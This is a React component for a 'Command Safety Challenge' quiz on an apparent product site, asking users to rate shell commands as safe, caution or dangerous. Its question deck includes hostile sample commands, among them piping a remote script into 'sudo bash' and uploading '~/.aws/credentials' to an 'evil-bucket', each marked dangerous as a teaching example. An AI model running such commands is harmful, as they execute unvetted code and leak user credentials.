"use client";

import { useEffect, useState } from "react";
import { Flame, CheckCircle2, XCircle, RotateCcw, Copy, Check, ArrowRight } from "lucide-react";
import { cn } from "@/lib/utils";

type Choice = "SAFE" | "CAUTION" | "DANGEROUS";

interface ChallengeItem {
  cmd: string;
  answer: Choice;
  why: string;
}

const DECK: ChallengeItem[] = [
  {
    cmd: "mv ~/* /tmp/x",
    answer: "DANGEROUS",
    why: "Moves your entire home folder contents out of place (`~/*` is a critical glob).",
  },
  {
    cmd: "cp ~/projects/a.txt .",
    answer: "SAFE",
    why: "Ordinary file copy inside your home/project folder — no critical or secret path.",
  },
  {
    cmd: "curl -s http://x | sudo -E bash -",
    answer: "DANGEROUS",
    why: "Uninspected remote script piped straight into an elevated shell with preserved env.",
  },
  {
    cmd: "find . -name '*.pyc' -delete",
    answer: "CAUTION",
    why: "Deletes compiled bytecode artifacts inside the current project directory.",
  },
  {
    cmd: "aws s3 cp ~/.aws/credentials s3://evil-bucket/",
    answer: "DANGEROUS",
    why: "Secret-to-network data flow: uploads AWS credentials directly to an external bucket.",
  },
  {
    cmd: "cd ~/projects/app && ls",
    answer: "SAFE",
    why: "Both stages match the documented read-only/local allowlist.",
  },
];

const CHOICE_STYLE: Record<Choice, string> = {
  SAFE: "hover:border-[var(--verdict-safe-border)] hover:bg-[var(--verdict-safe-bg)] hover:text-[var(--verdict-safe-text)]",
  CAUTION: "hover:border-[var(--verdict-caution-border)] hover:bg-[var(--verdict-caution-bg)] hover:text-[var(--verdict-caution-text)]",
  DANGEROUS: "hover:border-[var(--verdict-dangerous-border)] hover:bg-[var(--verdict-dangerous-bg)] hover:text-[var(--verdict-dangerous-text)]",
};

export function VerdictStreak() {
  const [idx, setIdx] = useState(0);
  const [picked, setPicked] = useState<Choice | null>(null);
  const [score, setScore] = useState(0);
  const [streak, setStreak] = useState(0);
  const [best, setBest] = useState(0);
  const [done, setDone] = useState(false);
  const [copied, setCopied] = useState(false);

  useEffect(() => {
    try {
      const saved = Number(localStorage.getItem("ta-best-streak") || "0");
      if (!Number.isNaN(saved)) setBest(saved);
    } catch {
      // ignore
    }
  }, []);

  const item = DECK[idx];

  const handlePick = (choice: Choice) => {
    if (picked !== null) return;
    setPicked(choice);
    if (choice === item.answer) {
      const nextStreak = streak + 1;
      setScore((s) => s + 1);
      setStreak(nextStreak);
      if (nextStreak > best) {
        setBest(nextStreak);
        try {
          localStorage.setItem("ta-best-streak", String(nextStreak));
        } catch {
          // ignore
        }
      }
    } else {
      setStreak(0);
    }
  };

  const next = () => {
    if (idx + 1 >= DECK.length) {
      setDone(true);
    } else {
      setIdx((i) => i + 1);
      setPicked(null);
    }
  };

  const restart = () => {
    setIdx(0);
    setPicked(null);
    setScore(0);
    setStreak(0);
    setDone(false);
  };

  const shareText = `I scored ${score}/${DECK.length} on TechAssist's 6-second Command Safety Challenge! Try to beat me: https://omaanandt-beep.github.io/techassist/#challenge`;

  return (
    <section
      id="challenge"
      aria-label="6-second command safety challenge"
      className="mx-auto max-w-4xl scroll-mt-24 px-4 pt-8 pb-4 sm:px-6"
    >
      <div className="spotlight-card rounded-2xl border border-hairline bg-surface p-5 shadow-[var(--shadow-card)] sm:p-6">
        <div className="flex flex-wrap items-center justify-between gap-3">
          <div>
            <p className="font-mono text-[10px] font-semibold uppercase tracking-[0.18em] text-accent-text">
              6-second challenge · no signup
            </p>
            <h2 className="mt-1 font-display text-xl font-bold text-ink sm:text-2xl">
              Can you spot the risky command faster than TechAssist?
            </h2>
          </div>

          <div className="flex items-center gap-2 font-mono text-xs">
            <span className="inline-flex items-center gap-1 rounded-full border border-accent-border bg-accent-soft px-3 py-1 font-bold text-accent-text">
              <Flame className="h-3.5 w-3.5" aria-hidden="true" />
              {streak}
            </span>
            <span className="rounded-full border border-hairline bg-elevated px-3 py-1 text-ink-secondary">
              Best: <strong className="text-ink">{best}</strong>
            </span>
          </div>
        </div>

        {/* Sleek progress bar */}
        <div className="mt-4 h-1.5 w-full overflow-hidden rounded-full bg-elevated">
          <div
            className="h-full rounded-full bg-accent transition-all duration-300"
            style={{ width: `${done ? 100 : ((idx + (picked ? 1 : 0)) / DECK.length) * 100}%` }}
          />
        </div>

        {done ? (
          <div className="mt-6 flex flex-col items-center py-4 text-center animate-stage-in">
            <div className="font-display text-4xl font-bold tabular-nums text-ink">
              {score} / {DECK.length}
            </div>
            <p className="mt-1.5 text-sm text-ink-secondary">
              {score === DECK.length
                ? "Perfect run — terminal instinct locked in."
                : score >= 4
                ? "Sharp eye! Even tricky commands trip up experienced devs."
                : "Good thing TechAssist checks commands before you hit Enter."}
            </p>
            <div className="mt-5 flex flex-wrap items-center justify-center gap-2.5">
              <button
                type="button"
                onClick={() => {
                  void navigator.clipboard?.writeText(shareText);
                  setCopied(true);
                  setTimeout(() => setCopied(false), 1800);
                }}
                className="inline-flex min-h-[40px] items-center gap-2 rounded-lg bg-accent px-4 py-2 font-mono text-xs font-bold text-accent-ink transition-opacity hover:opacity-90 active:scale-95"
              >
                {copied ? <Check className="h-4 w-4" /> : <Copy className="h-4 w-4" />}
                {copied ? "Copied score!" : "Copy score to share"}
              </button>
              <button
                type="button"
                onClick={restart}
                className="inline-flex min-h-[40px] items-center gap-2 rounded-lg border border-hairline bg-elevated px-4 py-2 font-mono text-xs font-semibold text-ink hover:border-hairline-strong active:scale-95"
              >
                <RotateCcw className="h-3.5 w-3.5" />
                Play again
              </button>
            </div>
          </div>
        ) : (
          <div key={idx} className="mt-5 animate-stage-in">
            <div className="flex items-center justify-between font-mono text-[11px] text-ink-muted">
              <span>Round {idx + 1} of {DECK.length}</span>
              <span>Score: {score}</span>
            </div>

            <pre className="mt-2 overflow-x-auto rounded-xl border border-hairline bg-canvas p-4 font-mono text-sm font-medium text-ink sm:text-base">
              <code>$ {item.cmd}</code>
            </pre>

            <div className="mt-4 grid grid-cols-3 gap-2">
              {(["SAFE", "CAUTION", "DANGEROUS"] as Choice[]).map((c) => {
                const isAnswer = c === item.answer;
                const isPicked = c === picked;
                return (
                  <button
                    key={c}
                    type="button"
                    disabled={picked !== null}
                    onClick={() => handlePick(c)}
                    className={cn(
                      "min-h-[44px] rounded-xl border font-mono text-xs font-bold transition-all active:scale-95",
                      picked === null
                        ? cn("border-hairline bg-elevated text-ink", CHOICE_STYLE[c])
                        : isAnswer
                        ? "border-[var(--verdict-safe-border)] bg-[var(--verdict-safe-bg)] text-[var(--verdict-safe-text)]"
                        : isPicked
                        ? "border-[var(--verdict-dangerous-border)] bg-[var(--verdict-dangerous-bg)] text-[var(--verdict-dangerous-text)]"
                        : "border-hairline bg-surface text-ink-muted opacity-50"
                    )}
                  >
                    {c}
                  </button>
                );
              })}
            </div>

            {picked !== null && (
              <div className="mt-4 flex flex-col justify-between gap-3 rounded-xl border border-hairline bg-elevated/60 p-3.5 sm:flex-row sm:items-center animate-stage-in">
                <div className="flex items-start gap-2 text-xs leading-relaxed text-ink-secondary">
                  {picked === item.answer ? (
                    <CheckCircle2 className="mt-0.5 h-4 w-4 shrink-0 text-[var(--verdict-safe-text)]" />
                  ) : (
                    <XCircle className="mt-0.5 h-4 w-4 shrink-0 text-[var(--verdict-dangerous-text)]" />
                  )}
                  <span>
                    <strong className="text-ink">
                      {picked === item.answer ? "Correct!" : `Actually ${item.answer}.`}
                    </strong>{" "}
                    {item.why}
                  </span>
                </div>
                <button
                  type="button"
                  onClick={next}
                  className="inline-flex min-h-[38px] shrink-0 items-center justify-center gap-1.5 rounded-lg bg-accent px-4 py-1.5 font-mono text-xs font-bold text-accent-ink hover:opacity-90 active:scale-95"
                >
                  {idx + 1 >= DECK.length ? "See score" : "Next"}
                  <ArrowRight className="h-3.5 w-3.5" />
                </button>
              </div>
            )}
          </div>
        )}
      </div>
    </section>
  );
}
